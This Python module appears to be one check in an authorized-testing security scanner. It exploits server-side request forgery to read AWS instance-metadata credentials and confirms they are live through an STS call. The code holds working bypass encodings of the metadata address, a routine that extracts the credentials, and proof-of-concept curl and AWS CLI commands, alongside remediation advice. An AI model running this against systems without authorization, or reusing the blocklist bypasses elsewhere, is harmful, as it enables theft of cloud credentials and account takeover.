"""SSRF to instance-metadata credential theft.

This is the pivot at the centre of nearly every published AWS breach chain and
of the public AWS attack ranges: an application that fetches a URL on the
server side is turned into a reader of the EC2 instance metadata service, and
the instance role credentials it returns are then usable from anywhere in the
world until they expire.

The check takes a URL containing the marker `FUZZ`, substitutes metadata
endpoints into it, and looks for the specific response shapes that only the
metadata service produces. It then proves the credentials are live by calling
sts:GetCallerIdentity with them - a response naming a real role ARN is not
something a false positive can produce.

Because this actively exploits a vulnerability rather than observing a
configuration, it runs only with --authorized.
"""

from __future__ import annotations

import json
import re
from dataclasses import dataclass, field
from typing import List, Optional, Tuple

from ..evidence import Evidence
from ..findings import Confidence, Finding, Severity
from ..sigv4 import Credentials, caller_identity
from .base import CheckContext, Outcome, TargetReport

IMDS_IP = "169.254.169.254"
ECS_IP = "169.254.170.2"

# Representations of the metadata address that defeat naive blocklists. A filter
# that string-matches "169.254.169.254" misses every one of these.
IMDS_HOSTS: Tuple[Tuple[str, str], ...] = (
    (f"http://{IMDS_IP}", "literal IPv4 address"),
    ("http://instance-data", "the instance-data hostname AWS resolves internally"),
    ("http://2852039166", "the address as a decimal integer"),
    ("http://0251.0376.0251.0376", "the address in octal notation"),
    ("http://0xA9FEA9FE", "the address in hexadecimal"),
    (f"http://[::ffff:{IMDS_IP}]", "IPv6-mapped IPv4 form"),
    (f"http://{IMDS_IP}.nip.io", "a public DNS name resolving to the metadata address"),
)

CREDENTIAL_PATH = "/latest/meta-data/iam/security-credentials/"

REFERENCES = [
    "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-options.html",
    "https://github.com/RhinoSecurityLabs/cloudgoat",
    "https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/index.html",
]

_ROLE_NAME = re.compile(r"^[A-Za-z0-9+=,.@_-]{1,64}$")


@dataclass
class SsrfOutcome:
    reachable: bool = False
    representation: str = ""
    role_name: str = ""
    credentials: Optional[Credentials] = None
    arn: str = ""
    account: str = ""
    evidence: List[Evidence] = field(default_factory=list)


def _fetch(ctx: CheckContext, template: str, inner: str, label: str) -> Tuple[str, Evidence]:
    from urllib.parse import quote

    url = template.replace("FUZZ", quote(inner, safe=""))
    if url == template:  # marker absent, treat the template as a prefix
        url = template + quote(inner, safe="")
    result = ctx.client.request("GET", url, label, allow_redirects=False)
    return (result.text or ""), result.evidence


def _looks_like_role_listing(body: str) -> Optional[str]:
    """The credentials path returns a bare role name, one per line, nothing else."""
    lines = [line.strip() for line in body.strip().splitlines() if line.strip()]
    if not lines or len(lines) > 5:
        return None
    for line in lines:
        if _ROLE_NAME.match(line) and "<" not in line and "{" not in line:
            return line
    return None


def check_ssrf_to_imds(ctx: CheckContext, report: TargetReport) -> None:
    template = ctx.config.ssrf_url or ""
    report.service = "EC2 / IMDS"
    report.resource = template

    if not ctx.config.authorized:
        report.record(
            "ssrf:imds-credential-theft",
            Outcome.SKIPPED,
            "the SSRF probe actively exploits the target to retrieve credentials; re-run with "
            "--authorized to confirm you have permission",
        )
        return

    outcome = SsrfOutcome()

    for host, representation in IMDS_HOSTS:
        body, evidence = _fetch(
            ctx, template, host + CREDENTIAL_PATH, f"ssrf:imds ({representation})"
        )
        outcome.evidence.append(evidence)
        role = _looks_like_role_listing(body)
        if role:
            outcome.reachable = True
            outcome.representation = representation
            outcome.role_name = role
            break

    if not outcome.reachable:
        _try_ecs(ctx, report, template, outcome)
        if not outcome.reachable:
            report.record(
                "ssrf:imds-credential-theft",
                Outcome.NOT_VULNERABLE,
                f"none of the {len(IMDS_HOSTS)} metadata address representations produced a "
                "credential listing through this URL",
                outcome.evidence,
            )
            return

    if outcome.role_name:
        body, evidence = _fetch(
            ctx,
            template,
            f"http://{IMDS_IP}{CREDENTIAL_PATH}{outcome.role_name}",
            "ssrf:imds credentials",
        )
        outcome.evidence.append(evidence)
        _extract_credentials(body, outcome)

    if outcome.credentials is None:
        report.record(
            "ssrf:imds-credential-theft",
            Outcome.SUPPRESSED,
            "the metadata service was reachable but no credential document was returned; "
            "reported only as reachability, not as credential theft",
            outcome.evidence,
        )
        _report_reachable_only(ctx, report, outcome)
        return

    account, arn = caller_identity(ctx.client, outcome.credentials)
    outcome.arn = arn or ""
    outcome.account = account or ""

    if not arn:
        report.record(
            "ssrf:imds-credential-theft",
            Outcome.SUPPRESSED,
            "a credential-shaped document was retrieved but sts:GetCallerIdentity did not "
            "validate it; not reported without proof the credentials work",
            outcome.evidence,
        )
        return

    report.facts["stolen_role_arn"] = arn
    report.facts["account_id"] = account
    report.facts["imds_bypass_representation"] = outcome.representation

    report.add(
        Finding(
            check_id="SSRF-IMDS-CREDENTIAL-THEFT",
            title="Server-side request forgery yields live AWS instance credentials",
            target=ctx.target.raw,
            resource=template,
            service="EC2",
            severity=Severity.CRITICAL,
            confidence=Confidence.CONFIRMED,
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
            summary=(
                f"The request-forgery point at {template} reached the instance metadata service "
                f"using the {outcome.representation}, retrieved the credentials of instance role "
                f"{outcome.role_name}, and those credentials authenticated successfully as {arn}"
                + (f" in account {account}." if account else ".")
            ),
            impact=(
                "This is a complete, unauthenticated path from a web request to AWS API access. "
                "The credentials are ordinary temporary credentials: they work from any machine "
                "on the internet, not only from the compromised instance, and they carry every "
                "permission of the instance role. What that permits follows directly from the "
                "role - typically S3 access, Secrets Manager or Parameter Store reads, and "
                "often enough IAM or PassRole permissions to escalate to account administrator. "
                "Because the calls are made with a legitimate role, they blend into normal "
                "activity and are distinguishable only by source address. The credentials also "
                "renew: as long as the SSRF exists, an attacker refreshes them indefinitely, so "
                "expiry provides no containment. The metadata service was reached through the "
                f"{outcome.representation}, which means any blocklist in front of it is being "
                "bypassed rather than enforced."
            ),
            poc="\n".join(
                [
                    "# 1. Enumerate the instance role through the forged request:",
                    f"curl -s '{template.replace('FUZZ', 'http://' + IMDS_IP + CREDENTIAL_PATH)}'",
                    f"#   -> {outcome.role_name}",
                    "",
                    "# 2. Retrieve its credentials:",
                    f"curl -s '{template.replace('FUZZ', 'http://' + IMDS_IP + CREDENTIAL_PATH + outcome.role_name)}'",
                    "#   -> AccessKeyId / SecretAccessKey / Token",
                    "",
                    "# 3. Use them from anywhere:",
                    "export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...",
                    "aws sts get-caller-identity",
                    f"#   -> Arn: {arn}",
                    f"#   -> Account: {account or 'n/a'}",
                    "",
                    f"# The address representation that worked: {outcome.representation}",
                ]
            ),
            validation_steps=[
                "the forged request returned a bare IAM role name from the metadata credentials "
                "path, a response shape no ordinary web endpoint produces",
                "a second forged request returned a credential document for that role",
                "sts:GetCallerIdentity signed with those credentials returned a valid role ARN, "
                "proving they are live rather than merely well-formed",
            ],
            remediation=(
                "Fix both layers. In the application, resolve the destination host and reject "
                "any request to link-local, loopback and private ranges after resolution, "
                "following redirects with the same check - an allow-list of permitted hosts is "
                "stronger than a blocklist, which this test bypassed. On the instance, require "
                "IMDSv2 (HttpTokens=required) and set HttpPutResponseHopLimit to 1, which alone "
                "closes the credential path because a forged GET cannot complete the token "
                "exchange. Then rotate the instance role credentials and review CloudTrail for "
                "use of that role from unexpected addresses."
            ),
            evidence=outcome.evidence,
            references=REFERENCES,
            details={
                "role": outcome.role_name,
                "arn": arn,
                "account": account,
                "bypass": outcome.representation,
            },
        )
    )
    report.record(
        "ssrf:imds-credential-theft",
        Outcome.VULNERABLE,
        f"live credentials for {arn} retrieved through the SSRF",
        outcome.evidence,
    )


def _try_ecs(ctx: CheckContext, report: TargetReport, template: str, outcome: SsrfOutcome) -> None:
    """Containers on ECS expose credentials on a different address and path."""
    for path in ("/v2/credentials/", "/v2/metadata", "/creds"):
        body, evidence = _fetch(ctx, template, f"http://{ECS_IP}{path}", "ssrf:ecs-metadata")
        outcome.evidence.append(evidence)
        if "AccessKeyId" in body or "RoleArn" in body:
            outcome.reachable = True
            outcome.representation = "ECS task metadata endpoint (169.254.170.2)"
            _extract_credentials(body, outcome)
            return


def _extract_credentials(body: str, outcome: SsrfOutcome) -> None:
    try:
        document = json.loads(body)
    except (ValueError, TypeError):
        return
    if not isinstance(document, dict):
        return
    access = document.get("AccessKeyId")
    secret = document.get("SecretAccessKey")
    token = document.get("Token") or document.get("SessionToken")
    if access and secret:
        outcome.credentials = Credentials(
            access_key=str(access),
            secret_key=str(secret),
            session_token=str(token) if token else None,
            source="ssrf-imds",
        )


def _report_reachable_only(ctx: CheckContext, report: TargetReport, outcome: SsrfOutcome) -> None:
    report.add(
        Finding(
            check_id="SSRF-IMDS-REACHABLE",
            title="Server-side request forgery reaches the instance metadata service",
            target=ctx.target.raw,
            resource=ctx.config.ssrf_url or "",
            service="EC2",
            severity=Severity.HIGH,
            confidence=Confidence.CONFIRMED,
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N",
            summary=(
                f"The forged request reached the metadata service using the "
                f"{outcome.representation} and enumerated instance role "
                f"{outcome.role_name or '(unnamed)'}, but no credential document was returned."
            ),
            impact=(
                "Reaching the metadata service is the hard part of this attack chain, and it "
                "has been achieved. The credential document was not retrieved on this attempt, "
                "which usually means IMDSv2 is enforced or the exact path needs adjusting - but "
                "the network path from an attacker-controlled URL to the link-local metadata "
                "address exists, and the same primitive also exposes user data, the instance "
                "identity document and internal network details that support further attack."
            ),
            poc=(
                f"curl -s '{(ctx.config.ssrf_url or '').replace('FUZZ', 'http://' + IMDS_IP + CREDENTIAL_PATH)}'\n"
                f"#   -> {outcome.role_name}"
            ),
            validation_steps=[
                "the forged request returned a metadata-service response shape",
                "no valid credential document followed, so credential theft is not claimed",
            ],
            remediation=(
                "Block link-local and private destinations in the application after DNS "
                "resolution, and require IMDSv2 with a hop limit of 1 on the instance."
            ),
            evidence=outcome.evidence,
            references=REFERENCES,
        )
    )
